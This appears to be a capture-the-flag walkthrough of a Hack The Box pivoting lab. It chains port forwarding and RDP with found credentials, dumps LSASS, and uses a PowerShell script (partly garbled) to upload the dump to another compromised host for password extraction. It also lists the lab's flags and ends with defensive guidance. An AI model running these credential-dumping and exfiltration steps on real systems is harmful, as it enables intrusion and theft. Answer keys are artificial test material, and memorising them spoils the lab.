The full details of how to install and set Ligolo for pivoting can be found in
‘Attacking Enterprise Networks’ writeup, pages 51-54. So it will not be repeated
here.
From this point forward we assume there is a working pivoting from the
pwnbox to target machine 2.

[img: Figure 38.1 — Lab execution and output verification (Page 38)]
Figure 38.1 — Lab execution and output verification (Page 38)

[img: Figure 38.2 — Lab execution and output verification (Page 38)]
Figure 38.2 — Lab execution and output verification (Page 38)

Once the Ligolo is set and direct connection to the ‘172.16.5.35’ is established
– let’s run nmap scan on it:

```
1
nmap 172.16.5.35 -sV
```

There are several running services on the machine, let’s try the RDP , with the
credentials found
Running more thorough scan on the service:

```
1
nmap 172.16.5.35 -sV -A -p 3389
```

We can determine the hostname of the machine is ‘PIVOT-SRV01’, which seems
similar enough to ‘server01’, so let’s RDP to the machine with the credentials
found in the ‘for-admin-eyes-only’ file – ‘mlefay:Plain Human work!’

[img: Figure 39.1 — Lab execution and output verification (Page 39)]
Figure 39.1 — Lab execution and output verification (Page 39)

[img: Figure 39.2 — Lab execution and output verification (Page 39)]
Figure 39.2 — Lab execution and output verification (Page 39)

```
1
xfreerdp /v:172.16.5.35 /u:mlefay /p:'Plain Human work!' /dynamic-resolution
```

We are in!
Let’s obtain the flag from ‘C:\Flag.txt’:

[img: Figure 40.1 — Lab execution and output verification (Page 40)]
Figure 40.1 — Lab execution and output verification (Page 40)

[img: Figure 40.2 — Lab execution and output verification (Page 40)]
Figure 40.2 — Lab execution and output verification (Page 40)

Lab Question (Page 41): In previous pentests against Inlanefreight, we have seen that they have a bad habit of utilizing accounts with services in a way that exposes the users credentials and the network as a whole. What user is vulnerable?

Flag / Answer: `vfrank`

#### Technical Methodology & Exploit Execution:

we will get the LSASS dump from the target machine 2 (‘172.16.5.35’)
(for more details – refer to the ‘Password Attacks writeup -  ‘Attacking LSASS’
section, page 18).
We open task manager, and look for ‘Local Security Authority Process’, right
click on it and ‘Create dump file’:

And we get this prompt:

Let’s go to the directory:

[img: Figure 41.1 — Lab execution and output verification (Page 41)]
Figure 41.1 — Lab execution and output verification (Page 41)

[img: Figure 41.2 — Lab execution and output verification (Page 41)]
Figure 41.2 — Lab execution and output verification (Page 41)

Here is the file. We need to get it to the pwnbox for analysis.
For that we will get a crude python server I made that can handle uploads, let’s
call it ‘server.py’, and get it to target machine 1:

```
1
scp -i id_rsa server.py webadmin@<target-IP>:~/
```

and let’s run it on the target machine 1 (which has python3 already installed):

```
1
python3 server.py
```

and the server will run on port 8080

While the server is running, open powershell on target machine 2, in the folder
where ‘lsass.DMP’ is located, and run the following powershell script:
$filePath = “.\lsass.DMP”
$targetUrl = “http://172.16.5.15:8080/upload”
# Create a WebClient object
$webClient = New-Object System.Net.WebClient
$webClient.Headers.Add(“filename”,
[System.IO.Path]::GetFileName($filePath))
$WebClient.Headers.Add(“Authorization”, “Basic “ + $AuthStr)
$WebClient.Headers.Add(“X-Atlassian-Token”, “nocheck”)
# Upload the file
$WebClient.UploadFile($targetUrl, (Get-Location).Path + “"

- $filePath)
Write-Output “File uploaded successfully”
Uploading the file to target machine 1, with the IP of the internal network
(‘172.16.5.15’).
Upon uploading, we will get the 200 POST code on the server:

[img: Figure 42.1 — Lab execution and output verification (Page 42)]
Figure 42.1 — Lab execution and output verification (Page 42)

[img: Figure 42.2 — Lab execution and output verification (Page 42)]
Figure 42.2 — Lab execution and output verification (Page 42)

And file uploaded successfully on the client:

- *

And now ‘lsass.DMP is on the target machine 1.
Let’s get it to the pwnbox.
Let’s run the normal python server in the target machine 1:

```
1
python3 -m http.server 8080
```

and download it on the pwnbox:

```
1
wget http://<target-IP>:8080/lsass.DMP
```

[img: Figure 43.1 — Lab execution and output verification (Page 43)]
Figure 43.1 — Lab execution and output verification (Page 43)

[img: Figure 43.2 — Lab execution and output verification (Page 43)]
Figure 43.2 — Lab execution and output verification (Page 43)

[img: Figure 43.3 — Lab execution and output verification (Page 43)]
Figure 43.3 — Lab execution and output verification (Page 43)

[img: Figure 43.4 — Lab execution and output verification (Page 43)]
Figure 43.4 — Lab execution and output verification (Page 43)

The lsass.DMP in on the pwnbox.
Now to analyse it, we will install the tool ‘pypykatz’ using pip3:

```
1
pip3 install pypykatz
```

and when installed, let’s analyze the lsass content with the tool, the output size
may be overwhelming, so we will grep for ‘Password’
pypykatz lsa minidump lsass.DMP | grep Password

- *
Somewhere along the gibberish we will find this:

We found a valid password – ‘Imply wet Unmasked!’, but to whom it belongs
to?

We will determine that with by searching for the found password within the
lsass analysis:
pypykatz lsa minidump lsass.DMP | grep ‘Imply wet Unmasked!’
-B 2
for every occurrences of the password – we print it and the 2 lines above it (‘-B
2’):

[img: Figure 44.1 — Lab execution and output verification (Page 44)]
Figure 44.1 — Lab execution and output verification (Page 44)

[img: Figure 44.2 — Lab execution and output verification (Page 44)]
Figure 44.2 — Lab execution and output verification (Page 44)

[img: Figure 44.3 — Lab execution and output verification (Page 44)]
Figure 44.3 — Lab execution and output verification (Page 44)

Lab Question (Page 45): For your next hop enumerate the networks and then utilize a common remote access solution to pivot. Submit the C:\Flag.txt located on the workstation.

Flag / Answer: `N3tw0rk-H0pp1ng-f0R-FuN`

#### Technical Methodology & Exploit Execution:

running ‘ipconfig’ on the target machine 2:

Reveals a second internal network ‘172.16.6.0’, which currently is unreachable
from either the pwnbox or the first target machine. we will have to change it.
First let’s use the target machine 2 to network scan the ‘172.16.6.0’ network,
we will use the powershell script:
$subnet = “172.16.6.”
$activeHosts = @()

for ($i = 1; $i -le 254; $i++) {
$ip = $subnet + $i
$pingResult = ping -n 1 -w 1000 $ip

if ($pingResult -match “Reply from $ip”) {
$activeHosts += $ip
Write-Host “$ip is active”
}
}

Write-Host “`nActive hosts:”
$activeHosts

[img: Figure 45.1 — Lab execution and output verification (Page 45)]
Figure 45.1 — Lab execution and output verification (Page 45)

#### Technical Methodology & Exploit Execution:

netsh.exe interface portproxy show v4tov4

The port forwarding rule is established. Now we can RDP connect to 172.16.6.25
from the pwnbox (as we already have established forwarding from the pwnbox
to 172.16.5.35 + the port forwarding in 172.16.5.35 – combined we have pivot
from the pwnbox to 172.16.6.25).
We will use the command:

```
1
2
xfreerdp /v:172.16.5.35:8080 /u:vfrank /p:'Imply wet
Unmasked!' /dynamic-resolution
```

[img: Figure 46.1 — Lab execution and output verification (Page 46)]
Figure 46.1 — Lab execution and output verification (Page 46)

[img: Figure 46.2 — Lab execution and output verification (Page 46)]
Figure 46.2 — Lab execution and output verification (Page 46)

Lab Question (Page 47): we are in! let’s get the flag from ‘C:\Flag.txt’ Question: Submit the contents of C:\Flag.txt located on the Domain Controller.

Flag / Answer: `3nd-0xf-Th3-R@inbow!`

#### Technical Methodology & Exploit Execution:

on ‘172.16.5.25’ – let’s open powershell (or cmd) and enter
ipconfig

[img: Figure 47.1 — Lab execution and output verification (Page 47)]
Figure 47.1 — Lab execution and output verification (Page 47)

[img: Figure 47.2 — Lab execution and output verification (Page 47)]
Figure 47.2 — Lab execution and output verification (Page 47)

[img: Figure 47.3 — Lab execution and output verification (Page 47)]
Figure 47.3 — Lab execution and output verification (Page 47)

We have a THIRD internal network – 172.16.10.x where the target machine 3
(172.16.6.25) IP there is 172.16.10.25.

(let’s rehearse what we have so far) – pwnbox, target machine 1 (10.129.x.x) on
the default network.
Then target machine 1 in the first internal network 1 172.16.5.x – where its IP
there is 172.16.5.15.
In that first internal network, there is the target machine 2 whose IP is
172.16.5.35.

That target machine 2 is a member of a second internal network – 172.16.6.x.
Whose IP there is 172.16.6.35. In that second internal network there is a target
machine 3, whose IP there is 172.16.6.25.

Now the target machine 3 is also a member of a third internal network –
172.16.10.x. whose IP there is 172.16.10.25.
we need to investigate further the third internal network.

In the target machine 3 (that we had just obtained RDP to), open the file
explorer, and go to ‘This PC’:

[img: Figure 48.1 — Lab execution and output verification (Page 48)]
Figure 48.1 — Lab execution and output verification (Page 48)

There is this ‘Z:’ Network Drive of ‘AuromateDCAdmin’, let’s open it:

We have the flag right on the drive.

[img: Figure 49.1 — Lab execution and output verification (Page 49)]
Figure 49.1 — Lab execution and output verification (Page 49)

## Enterprise Defense & Mitigation Blueprint

To neutralize the attack vectors demonstrated throughout this module, security engineers and infrastructure administrators should implement layered defense-in-depth controls:

- Principle of Least Privilege (PoLP): Strictly segregate administrative rights, isolate service accounts into managed domains (gMSAs), and strip unnecessary capabilities (`CAP_SETUID`, `SeImpersonatePrivilege`).

- Input Validation & Parameterization: Neutralize command injection, LFI, and parameter tampering at the source by utilizing strict type allowlists, parameterized ORMs, and secure input sanitization.

- Network Boundary Segmentation: Isolate sensitive internal management ports (SSH, WinRM, SMB, RDP, SQL) behind bastion hosts and multi-factor VPN gateways with network-level microsegmentation.

- Telemetry & Threat Detection: Forward audit logs (Sysmon, Windows Event Logs, Linux Auditd, Zeek) to a centralized SIEM with behavioral rules targeting anomalous process spawning (`cmd.exe` from `w3wp.exe`, unexpected SUID execution, or mass port probing).

## MITRE ATT&CK Mapping & Threat Matrix

| Security Domain | Mapping Specification |

| Primary Tactic | Enterprise Penetration Testing & Adversary Simulation |

| Mitre Techniques | T1090.001, T1090.002, T1572 |

| Common Weakness Enumerations | CWE-284 |

### Adversary Tradecraft & Technique Breakdown

| Technique ID | Technique Name | Tactic | Applied Offensive / Defensive Context |

| T1090.001 | Proxy: Internal Proxy | Command and Control | Routing traffic through compromised intermediate hosts |

| T1090.002 | Proxy: External Proxy | Command and Control | Chaining reverse tunnels out of restricted internal zones |

| T1572 | Protocol Tunneling | Command and Control | Encapsulating raw TCP/UDP within SSH, HTTP, or DNS tunnels |

### Identified Common Weakness Enumerations (CWE)

- [CWE-284 : Improper Access Control - Insufficient Network Perimeter Isolation](https://cwe.mitre.org/data/definitions/284.html)

## Detection Engineering & Defensive Countermeasures

Modern enterprise security programs must implement proactive, layered defense-in-depth controls to detect and mitigate the techniques covered in this module:

- Monitor network edge firewalls for sustained SSH or reverse SOCKS proxy connections originating from internal servers.

- Deploy deep packet inspection (DPI) to detect protocol tunneling (e.g., SSH over port 80/443, DNS tunneling).

- Restrict host-to-host lateral communication through host-based firewalls (Windows Defender Firewall, iptables).

## Authoritative References & Recommended Reading

- [HTB Academy: Pivoting, Tunneling, and Port Forwarding](https://academy.hackthebox.com/module/158) — Official Hack The Box curriculum track

- [Chisel Fast TCP/UDP Tunneling Documentation](https://github.com/jpillora/chisel) — Chisel HTTP-based tunnel implementation

- [Ligolo-ng Modern Tun/Tap Pivoting Tool](https://github.com/nicocha30/ligolo-ng) — Modern multi-platform tunneling framework

- [RFC 4251: The Secure Shell (SSH) Protocol Architecture](https://www.ietf.org/rfc/rfc4251.txt) — Technical SSH port forwarding standards

 Fast Lab Solutions & Flags Summary Cheatsheet Component 

Exercise Summary

### Questions & Targets Summary

        Quick reference table of questions, target commands, and checkpoints covered in this module.
      

0 Questions

| Page / # | Lab Question | Flag / Answer | Walkthrough |

 Bottom Series Next/Previous Controls 

← Previous in series HTB Labs: Part 21 - Windows Privilege Escalation - Full Solutions
Next in series → HTB Labs: Part 23 - API Attacks - Full Solutions
